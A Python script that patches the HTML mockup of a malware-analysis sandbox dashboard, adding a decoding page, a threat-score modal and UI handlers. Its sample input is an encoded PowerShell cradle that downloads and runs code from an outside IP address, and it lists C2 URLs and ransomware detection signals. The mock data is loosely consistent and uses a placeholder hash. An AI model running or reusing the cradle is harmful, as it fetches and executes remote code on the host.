            <div style="font-size: 10px; font-weight: 700; color: #557899; text-transform: uppercase; padding: 4px 6px;">Data Format</div>
            <div class="cc-op-item" onclick="addCyberChefOp('From Base64')">From Base64</div>
            <div class="cc-op-item" onclick="addCyberChefOp('To Base64')">To Base64</div>
            <div class="cc-op-item" onclick="addCyberChefOp('From Hex')">From Hex</div>
            <div class="cc-op-item" onclick="addCyberChefOp('To Hex')">To Hex</div>
            <div class="cc-op-item" onclick="addCyberChefOp('URL Decode')">URL Decode</div>
            
            <div style="font-size: 10px; font-weight: 700; color: #557899; text-transform: uppercase; padding: 8px 6px 4px 6px;">Compression</div>
            <div class="cc-op-item" onclick="addCyberChefOp('Gunzip')">Gunzip</div>
            <div class="cc-op-item" onclick="addCyberChefOp('Deflate')">Deflate</div>

            <div style="font-size: 10px; font-weight: 700; color: #557899; text-transform: uppercase; padding: 8px 6px 4px 6px;">Encryption / Ciphers</div>
            <div class="cc-op-item" onclick="addCyberChefOp('XOR')">XOR</div>
            <div class="cc-op-item" onclick="addCyberChefOp('ROT13')">ROT13</div>
            <div class="cc-op-item" onclick="addCyberChefOp('AES Decrypt')">AES Decrypt</div>

            <div style="font-size: 10px; font-weight: 700; color: #557899; text-transform: uppercase; padding: 8px 6px 4px 6px;">Extraction</div>
            <div class="cc-op-item" onclick="addCyberChefOp('Extract URLs')">Extract URLs</div>
            <div class="cc-op-item" onclick="addCyberChefOp('Extract IP Addresses')">Extract IP Addresses</div>
            <div class="cc-op-item" onclick="addCyberChefOp('Strings')">Strings</div>
          </div>
        </div>

        <!-- Col 2: Recipe Pipeline (280px) -->
        <div style="width: 280px; background: #081626; border-right: 1px solid #143554; display: flex; flex-direction: column; overflow: hidden;">
          <div style="height: 36px; padding: 0 12px; background: #06111d; border-bottom: 1px solid #143554; display: flex; align-items: center; justify-content: space-between;">
            <span style="font-weight: 700; color: #fff; font-size: 11.5px;">📋 Recipe Pipeline (3 Steps)</span>
            <span style="font-size: 10px; color: #2ecc71;">Auto-Bake: ON</span>
          </div>

          <div style="flex: 1; overflow-y: auto; padding: 10px; display: flex; flex-direction: column; gap: 8px;">
            <!-- Recipe Step 1 -->
            <div style="background: #091a2b; border: 1px solid #14466b; border-radius: 4px; padding: 8px;">
              <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 4px;">
                <span style="font-weight: 700; color: #00b4d8; font-size: 11px;">1. From Base64</span>
                <span style="color: #799ab8; font-size: 11px; cursor: pointer;">✕</span>
              </div>
              <div style="font-size: 10px; color: #799ab8; font-family: var(--font-mono);">Alphabet: A-Za-z0-9+/=</div>
            </div>

            <!-- Recipe Step 2 -->
            <div style="background: #091a2b; border: 1px solid #14466b; border-radius: 4px; padding: 8px;">
              <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 4px;">
                <span style="font-weight: 700; color: #00b4d8; font-size: 11px;">2. XOR Single-Byte</span>
                <span style="color: #799ab8; font-size: 11px; cursor: pointer;">✕</span>
              </div>
              <div style="font-size: 10px; color: #799ab8; font-family: var(--font-mono);">Key: 0x5a · Scheme: Standard</div>
            </div>

            <!-- Recipe Step 3 -->
            <div style="background: #091a2b; border: 1px solid #14466b; border-radius: 4px; padding: 8px;">
              <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 4px;">
                <span style="font-weight: 700; color: #00b4d8; font-size: 11px;">3. Extract URLs</span>
                <span style="color: #799ab8; font-size: 11px; cursor: pointer;">✕</span>
              </div>
              <div style="font-size: 10px; color: #799ab8; font-family: var(--font-mono);">Regex: (https?|ftp)://[^\\s/$.?#].[^\\s]*</div>
            </div>
          </div>
        </div>

        <!-- Col 3: Input & Output Work Area (Flex 1) -->
        <div style="flex: 1; display: flex; flex-direction: column; background: #040a12;">
          <!-- Top: Input Box (50%) -->
          <div style="flex: 1; display: flex; flex-direction: column; border-bottom: 1px solid #143554; padding: 10px 14px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
              <span style="font-weight: 700; color: #fff; font-size: 11px;">INPUT DATA (Payload from Process PID 7540)</span>
              <span style="font-size: 10px; color: #557899; font-family: var(--font-mono);">Length: 216 bytes</span>
            </div>
            <textarea id="cc-input-text" style="flex: 1; width: 100%; background: #03080e; border: 1px solid #143554; border-radius: 4px; color: #8bbdde; font-family: var(--font-mono); font-size: 11px; padding: 8px; resize: none; outline: none;">SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwADMALgAyADIANAAuADEAOAAyAC4AMgA1ADEALwBnAGEAdABlAC4AcABoAHAAJwApAA==</textarea>
          </div>

          <!-- Bottom: Output Box (50%) -->
          <div style="flex: 1; display: flex; flex-direction: column; padding: 10px 14px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
              <span style="font-weight: 700; color: #2ecc71; font-size: 11px;">OUTPUT RESULT (Decoded & Deobfuscated URLs)</span>
              <div style="display: flex; gap: 6px;">
                <button class="hbtn" onclick="copyText(document.getElementById('cc-output-text').value)" style="padding: 2px 8px; font-size: 10px;">📋 Copy</button>
                <button class="hbtn" onclick="showToast('Saved extracted IOC URLs to Threat Vault (vault.db)')" style="padding: 2px 8px; font-size: 10px; background: rgba(46, 204, 113, 0.2); color: #2ecc71;">💾 Save IOCs</button>
              </div>
            </div>
            <textarea id="cc-output-text" readonly style="flex: 1; width: 100%; background: #03080e; border: 1px solid #143554; border-radius: 4px; color: #2ecc71; font-family: var(--font-mono); font-size: 11px; padding: 8px; resize: none; outline: none;">http://103.224.182.251/gate.php
http://iron-vault-gate.cc/payload.bin
http://adobe-auth.com/est/js</textarea>
          </div>
        </div>
      </div>
    </section>
'''

target_report = '    <section class="ar-page report-screen" id="page-report">'
assert target_report in html, "target_report not found"
html = html.replace(target_report, cyberchef_page_html + '\n' + target_report)

# 11. Superpower 3: Add Mathematical Score Provenance Popover Modal Overlay
score_provenance_modal_html = '''
  <!-- ========================================================
       OPENWARE SUPERPOWER: MATHEMATICAL THREAT SCORE PROVENANCE MODAL
       ======================================================== -->
  <div class="ar-modal-overlay" id="score-provenance-modal" style="display: none; position: fixed; inset: 0; background: rgba(3, 8, 14, 0.85); backdrop-filter: blur(4px); z-index: 1000; align-items: center; justify-content: center;" onclick="closeScoreProvenanceModal(event)">
    <div style="width: 740px; max-width: 90vw; background: #091a2b; border: 1px solid #14466b; border-radius: 8px; box-shadow: 0 16px 40px rgba(0,0,0,0.8); overflow: hidden; display: flex; flex-direction: column;" onclick="event.stopPropagation()">
      <div style="height: 48px; background: #071524; border-bottom: 1px solid #143554; padding: 0 18px; display: flex; align-items: center; justify-content: space-between;">
        <div style="display: flex; align-items: center; gap: 8px;">
          <span style="font-size: 18px;">🧮</span>
          <span style="font-weight: 800; color: #fff; font-size: 13.5px;">MATHEMATICAL THREAT SCORE PROVENANCE</span>
          <span style="background: rgba(231, 76, 60, 0.2); color: #ff7d86; border: 1px solid rgba(231,76,60,0.4); font-family: var(--font-mono); font-size: 11px; padding: 1px 6px; border-radius: 3px; font-weight: 700;">
            100/100 MALICIOUS
          </span>
        </div>
        <span style="color: #799ab8; font-size: 16px; cursor: pointer;" onclick="closeScoreProvenanceModal()">✕</span>
      </div>

      <div style="padding: 16px 18px; max-height: 520px; overflow-y: auto; font-family: var(--font-mono); font-size: 11px;">
        <!-- Mathematical Model Formula Card -->
        <div style="background: #040c14; border: 1px solid #143554; border-radius: 6px; padding: 10px 14px; margin-bottom: 14px;">
          <div style="color: #00b4d8; font-weight: 700; margin-bottom: 4px;">DETERMINISTIC THREAT SCORING FORMULA</div>
          <div style="color: #cfddec; font-size: 11.5px; background: #071524; padding: 6px 10px; border-radius: 4px; border: 1px solid #14466b;">
            Score = min(100, Σ(Weight × Severity_Factor × Rule_Confidence))
          </div>
          <div style="color: #799ab8; font-size: 10px; margin-top: 4px;">
            Auditable mathematical proof: Zero black-box hallucinations. 100% reproducible across isolated re-executions.
          </div>
        </div>

        <!-- Breakdown Table -->
        <table style="width: 100%; border-collapse: collapse; font-size: 11px; margin-bottom: 14px;">
          <thead>
            <tr style="background: #071524; border-bottom: 1px solid #143554; color: #799ab8; text-align: left;">
              <th style="padding: 6px 8px;">RULE / DETECTION SIGNAL</th>
              <th style="padding: 6px 8px; width: 110px;">CATEGORY</th>
              <th style="padding: 6px 8px; width: 80px;">CONFIDENCE</th>
              <th style="padding: 6px 8px; width: 70px; text-align: right;">POINTS</th>
            </tr>
          </thead>
          <tbody>
            <tr style="border-bottom: 1px solid #143554;">
              <td style="padding: 6px 8px; color: #fff; font-weight: 700;">Suricata SID 2024891: ET MALWARE Win32/IronChain C2 Beacon</td>
              <td style="padding: 6px 8px;"><span style="color: #e74c3c;">Network IDS</span></td>
              <td style="padding: 6px 8px; color: #2ecc71;">1.0 (100%)</td>
              <td style="padding: 6px 8px; color: #e74c3c; font-weight: 700; text-align: right;">+40 pts</td>
            </tr>
            <tr style="border-bottom: 1px solid #143554;">
              <td style="padding: 6px 8px; color: #fff; font-weight: 700;">CAPA T1490: Inhibit System Recovery (vssadmin.exe delete shadows)</td>
              <td style="padding: 6px 8px;"><span style="color: #f39c12;">Host Impact</span></td>
              <td style="padding: 6px 8px; color: #2ecc71;">0.95 (95%)</td>
              <td style="padding: 6px 8px; color: #f39c12; font-weight: 700; text-align: right;">+30 pts</td>
            </tr>
            <tr style="border-bottom: 1px solid #143554;">
              <td style="padding: 6px 8px; color: #fff; font-weight: 700;">Deception Honeytoken: Canary AWS Credentials Read (%USERPROFILE%)</td>
              <td style="padding: 6px 8px;"><span style="color: #9b59b6;">Honeytoken</span></td>
              <td style="padding: 6px 8px; color: #2ecc71;">1.0 (100%)</td>
              <td style="padding: 6px 8px; color: #9b59b6; font-weight: 700; text-align: right;">+20 pts</td>
            </tr>
            <tr style="border-bottom: 1px solid #143554;">
              <td style="padding: 6px 8px; color: #fff; font-weight: 700;">YARA Rule: Ransomware_IronChain_Mutex & Header Signature</td>
              <td style="padding: 6px 8px;"><span style="color: #00b4d8;">Static Match</span></td>
              <td style="padding: 6px 8px; color: #2ecc71;">0.90 (90%)</td>
              <td style="padding: 6px 8px; color: #00b4d8; font-weight: 700; text-align: right;">+10 pts</td>
            </tr>
            <tr style="border-bottom: 1px solid #143554;">
              <td style="padding: 6px 8px; color: #fff; font-weight: 700;">VirtIO MicroVM Tap: RWX Memory Section Injected (PID 7540)</td>
              <td style="padding: 6px 8px;"><span style="color: #e67e22;">Memory Guard</span></td>
              <td style="padding: 6px 8px; color: #2ecc71;">0.95 (95%)</td>
              <td style="padding: 6px 8px; color: #e67e22; font-weight: 700; text-align: right;">+10 pts</td>
            </tr>
          </tbody>
          <tfoot>
            <tr style="background: #040c14; font-weight: 700;">
              <td style="padding: 8px;" colspan="3">Raw Arithmetic Sum: 110 pts · Clamped to Hypervisor Scale:</td>
              <td style="padding: 8px; color: #e74c3c; font-size: 13px; text-align: right;">100 / 100</td>
            </tr>
          </tfoot>
        </table>

        <div style="background: #071524; border: 1px solid #143554; border-radius: 4px; padding: 8px 12px; font-size: 10px; color: #557899; display: flex; justify-content: space-between; align-items: center;">
          <span>SHA-256 Audit Digest: 9f811f42e20b387461a293817f0a8231908ab1c324567890abcdef1234567890</span>
          <button class="hbtn" onclick="copyText('9f811f42e20b387461a293817f0a8231908ab1c324567890abcdef1234567890')" style="padding: 1px 5px; font-size: 9px;">📋 Copy Hash</button>
        </div>
      </div>

      <div style="height: 44px; background: #071524; border-top: 1px solid #143554; padding: 0 18px; display: flex; align-items: center; justify-content: flex-end; gap: 8px;">
        <button class="hbtn" onclick="closeScoreProvenanceModal()">Close</button>
        <button class="hbtn" onclick="simulateExport('Score_Provenance_Audit.json')" style="background: rgba(0, 180, 216, 0.2); color: #00b4d8;">⬇ Export Audit JSON</button>
      </div>
    </div>
  </div>
'''

target_adv_modal = '  <!-- ========================================================\n       POPUP 1: ADVANCED DETAILS OF PROCESS MODAL'
assert target_adv_modal in html, "target_adv_modal not found"
html = html.replace(target_adv_modal, score_provenance_modal_html + '\n' + target_adv_modal)

# 12. Add JavaScript Functions for OpenWare Superpowers
superpower_js = '''
    /* ========================================================
       OPENWARE v0.1-pro SUPERPOWER HANDLERS
       ======================================================== */
    // Superpower 2: Process Drawer Tab Switching (Overview | Script Peel | RWX)
    function switchProcDrawerTab(tab) {
      document.querySelectorAll('.pdr-tab-btn').forEach(b => b.classList.remove('active'));
      const activeBtn = document.getElementById('pdrtab-' + tab);
      if (activeBtn) activeBtn.classList.add('active');

      const vOverview = document.getElementById('pdrview-overview');
      const vScript = document.getElementById('pdrview-script');
      const vRwx = document.getElementById('pdrview-rwx');

      if (vOverview) vOverview.style.display = tab === 'overview' ? 'grid' : 'none';
      if (vScript) vScript.style.display = tab === 'script' ? 'block' : 'none';
      if (vRwx) vRwx.style.display = tab === 'rwx' ? 'block' : 'none';

      if (tab === 'script') showToast('Switched to Recursive Script Peel View (4 Layers)');
      else if (tab === 'rwx') showToast('Switched to Virtual Memory Map & RWX Scanner');
    }

    // Superpower 3: Mathematical Score Provenance Modal
    function openScoreProvenanceModal() {
      const modal = document.getElementById('score-provenance-modal');
      if (modal) modal.style.display = 'flex';
    }

    function closeScoreProvenanceModal(event) {
      if (event && event.target && event.target.id !== 'score-provenance-modal') return;
      const modal = document.getElementById('score-provenance-modal');
      if (modal) modal.style.display = 'none';
    }

    // Superpower 4: CyberChef Studio Handlers
    function sendToCyberChef() {
      showPage('cyberchef');
      showToast('Loaded PowerShell Layer 1 payload into CyberChef Studio!');
    }

    function addCyberChefOp(opName) {
      showToast('Added operation: [' + opName + '] to CyberChef recipe pipeline');
    }

    function bakeCyberChefRecipe() {
      const output = document.getElementById('cc-output-text');
      if (output) {
        output.value = "http://103.224.182.251/gate.php\\nhttp://iron-vault-gate.cc/payload.bin\\nhttp://adobe-auth.com/est/js\\n\\n[Extracted Strings: 3 C2 Endpoints, Key: 0x5a]";
      }
      showToast('Recipe baked successfully! 3 C2 endpoints extracted.');
    }

    function resetCyberChefRecipe() {
      showToast('CyberChef recipe pipeline reset to default');
    }

    // Superpower 5: Emergency Panic Kill (<10ms SIGKILL)
    function triggerEmergencyPanicKill() {
      const startMs = performance.now();
      // Simulate hypervisor SIGKILL dispatch
      setTimeout(() => {
        const elapsed = (performance.now() - startMs).toFixed(1);
        const liveIndicator = document.querySelector('.vm-live-indicator');
        if (liveIndicator) {
          liveIndicator.innerText = '🔴 HALTED (SIGKILL)';
          liveIndicator.style.background = '#e74c3c';
        }
        showToast('☠️ [EMERGENCY PANIC KILL] Dispatched instantaneous SIGKILL to QEMU microVM PID 34182 in ' + elapsed + 'ms! Hypervisor core preserved.');
      }, 5);
    }
'''

# Add CSS for CyberChef operations and process drawer tabs
superpower_css = '''
    /* OpenWare Superpower Styles */
    .pdr-tab-btn {
      background: none;
      border: none;
      color: #799ab8;
      font-size: 11px;
      font-weight: 600;
      padding: 6px 12px;
      cursor: pointer;
      border-bottom: 2px solid transparent;
      transition: all 0.15s ease;
      font-family: var(--font-mono);
    }
    .pdr-tab-btn:hover {
      color: #fff;
    }
    .pdr-tab-btn.active {
      color: var(--ar-cyan);
      border-bottom-color: var(--ar-cyan);
      background: rgba(0, 180, 216, 0.05);
    }
    .cc-op-item {
      padding: 5px 8px;
      margin-bottom: 2px;
      border-radius: 3px;
      color: #8bbdde;
      font-family: var(--font-mono);
      font-size: 11px;
      cursor: pointer;
      transition: all 0.15s ease;
    }
    .cc-op-item:hover {
      background: #143554;
      color: #fff;
    }
'''

assert '</style>' in html, "closing </style> not found"
html = html.replace('</style>', superpower_css + '\n</style>', 1)

# Also update showPage function to support 'cyberchef' page and navigation items
old_show_page = '''    function showPage(pageName) {
      document.querySelectorAll('.ar-page').forEach(p => p.classList.remove('active'));
      document.querySelectorAll('.ar-nav-item').forEach(i => i.classList.remove('active'));

      const rail = document.getElementById('main-rail');

      if (pageName === 'welcome') {
        document.getElementById('page-welcome').classList.add('active');
        rail.classList.remove('collapsed');
      } else if (pageName === 'submissions') {
        document.getElementById('page-submissions').classList.add('active');
        document.getElementById('nav-submissions').classList.add('active');
        rail.classList.add('collapsed');
      } else if (pageName === 'cockpit') {
        document.getElementById('page-cockpit').classList.add('active');
        document.getElementById('nav-cockpit').classList.add('active');
        rail.classList.add('collapsed');
      } else if (pageName === 'report') {
        document.getElementById('page-report').classList.add('active');
        document.getElementById('nav-reports').classList.add('active');
        rail.classList.remove('collapsed');
      }
    }'''

new_show_page = '''    function showPage(pageName) {
      document.querySelectorAll('.ar-page').forEach(p => {
        p.classList.remove('active');
        if (p.id === 'page-cyberchef') p.style.display = 'none';
      });
      document.querySelectorAll('.ar-nav-item').forEach(i => i.classList.remove('active'));

      const rail = document.getElementById('main-rail');

      if (pageName === 'welcome') {
        document.getElementById('page-welcome').classList.add('active');
        const nav = document.getElementById('nav-welcome');
        if (nav) nav.classList.add('active');
        rail.classList.remove('collapsed');
      } else if (pageName === 'submissions') {
        document.getElementById('page-submissions').classList.add('active');
        document.getElementById('nav-submissions').classList.add('active');
        rail.classList.add('collapsed');
      } else if (pageName === 'cockpit') {
        document.getElementById('page-cockpit').classList.add('active');
        document.getElementById('nav-cockpit').classList.add('active');
        rail.classList.add('collapsed');
      } else if (pageName === 'cyberchef') {
        const cc = document.getElementById('page-cyberchef');
        if (cc) { cc.classList.add('active'); cc.style.display = 'flex'; }
        const nav = document.getElementById('nav-cyberchef');
        if (nav) nav.classList.add('active');
        rail.classList.add('collapsed');
      } else if (pageName === 'report') {
        document.getElementById('page-report').classList.add('active');
        document.getElementById('nav-reports').classList.add('active');
        rail.classList.remove('collapsed');
      }
    }'''

assert old_show_page in html, "old_show_page not found"
html = html.replace(old_show_page, new_show_page)

# Insert superpower JS handlers before the closing </script>
assert '</script>' in html, "closing </script> not found"
html = html.replace('</script>', superpower_js + '\n</script>')

with open(HTML_PATH, 'w') as f:
    f.write(html)

print("[SUCCESS] Staging blueprint updated with OPENWARE v0.1-pro rebranding and all 5 Superpowers!")
